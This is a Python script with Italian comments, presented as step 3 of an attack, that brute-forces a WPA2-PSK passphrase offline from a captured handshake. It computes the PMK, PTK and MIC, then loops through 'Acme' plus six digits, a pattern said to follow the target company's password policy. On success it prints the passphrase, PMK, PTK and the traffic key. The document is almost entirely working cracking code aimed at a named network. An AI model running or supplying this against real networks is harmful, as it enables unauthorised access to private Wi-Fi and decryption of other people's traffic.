"""
Passo 3: attacco a dizionario/brute-force offline sulla passphrase WPA2-PSK.

Per ogni candidato:
  PMK  = PBKDF2-HMAC-SHA1(passphrase, SSID, 4096, 32)
  PTK  = PRF-384(PMK, "Pairwise key expansion",
                 min(AA,SA)||max(AA,SA)||min(ANonce,SNonce)||max(ANonce,SNonce))
  KCK  = PTK[0:16]
  MIC' = HMAC-SHA1(KCK, frame_EAPOL_di_M2_con_MIC_azzerato)[:16]
  OK se MIC' == MIC letto dal pacchetto M2.

Uso (pattern "Acme" + 6 cifre, personalizza il mask-loop in fondo):
  python3 crack.py handshake.pkl Acme-WiFi
"""
import hmac, hashlib, pickle, time, sys
from cryptography.hazmat.primitives.kdf.pbkdf2 import PBKDF2HMAC
from cryptography.hazmat.primitives import hashes

def prf(key, a, b, length_bytes):
    """PRF IEEE 802.11 basata su HMAC-SHA1 (A e' una stringa ASCII null-terminated)."""
    out = b''
    i = 0
    while len(out) < length_bytes:
        out += hmac.new(key, a + b'\x00' + b + bytes([i]), hashlib.sha1).digest()
        i += 1
    return out[:length_bytes]

def compute_ptk(pmk, aa, sa, anonce, snonce):
    data = min(aa, sa) + max(aa, sa) + min(anonce, snonce) + max(anonce, snonce)
    return prf(pmk, b'Pairwise key expansion', data, 48)  # KCK(16)+KEK(16)+TK(16)

def load_handshake(pkl_path):
    return pickle.load(open(pkl_path, 'rb'))

def make_checker(hs, ssid):
    ssid_b = ssid.encode() if isinstance(ssid, str) else ssid
    AA, SA = hs['AP_mac'], hs['STA_mac']
    ANonce, SNonce = hs['ANonce'], hs['SNonce']
    mic_target = hs['MIC_M2']
    eapol = bytearray(hs['eapol_M2_full'])
    off = hs['mic_offset_in_eapol']
    assert bytes(eapol[off:off+16]) == mic_target, "offset del MIC errato!"
    eapol[off:off+16] = b'\x00' * 16
    eapol_for_mic = bytes(eapol)

    def check(passphrase: str):
        kdf = PBKDF2HMAC(algorithm=hashes.SHA1(), length=32, salt=ssid_b, iterations=4096)
        pmk = kdf.derive(passphrase.encode())
        ptk = compute_ptk(pmk, AA, SA, ANonce, SNonce)
        kck = ptk[0:16]
        mic = hmac.new(kck, eapol_for_mic, hashlib.sha1).digest()[:16]
        return (mic == mic_target), pmk, ptk
    return check

if __name__ == '__main__':
    if len(sys.argv) < 3:
        print(__doc__); sys.exit(1)
    pkl_path, ssid = sys.argv[1], sys.argv[2]
    hs = load_handshake(pkl_path)
    check = make_checker(hs, ssid)

    t0 = time.time()
    found = None
    # Mask attack: "Acme" + 6 cifre (policy IT di Acme) -> 10^6 candidati
    for i in range(1_000_000):
        pw = f'Acme{i:06d}'
        ok, pmk, ptk = check(pw)
        if ok:
            found = pw
            print("\nPASSPHRASE TROVATA:", pw)
            print("PMK:", pmk.hex())
            print("PTK:", ptk.hex())
            print("TK (per CCMP) :", ptk[32:48].hex())
            break
        if i % 20000 == 0:
            print(f"...{i} tentativi, {time.time()-t0:.1f}s", flush=True)
    if not found:
        print("Nessuna corrispondenza nel range testato.")
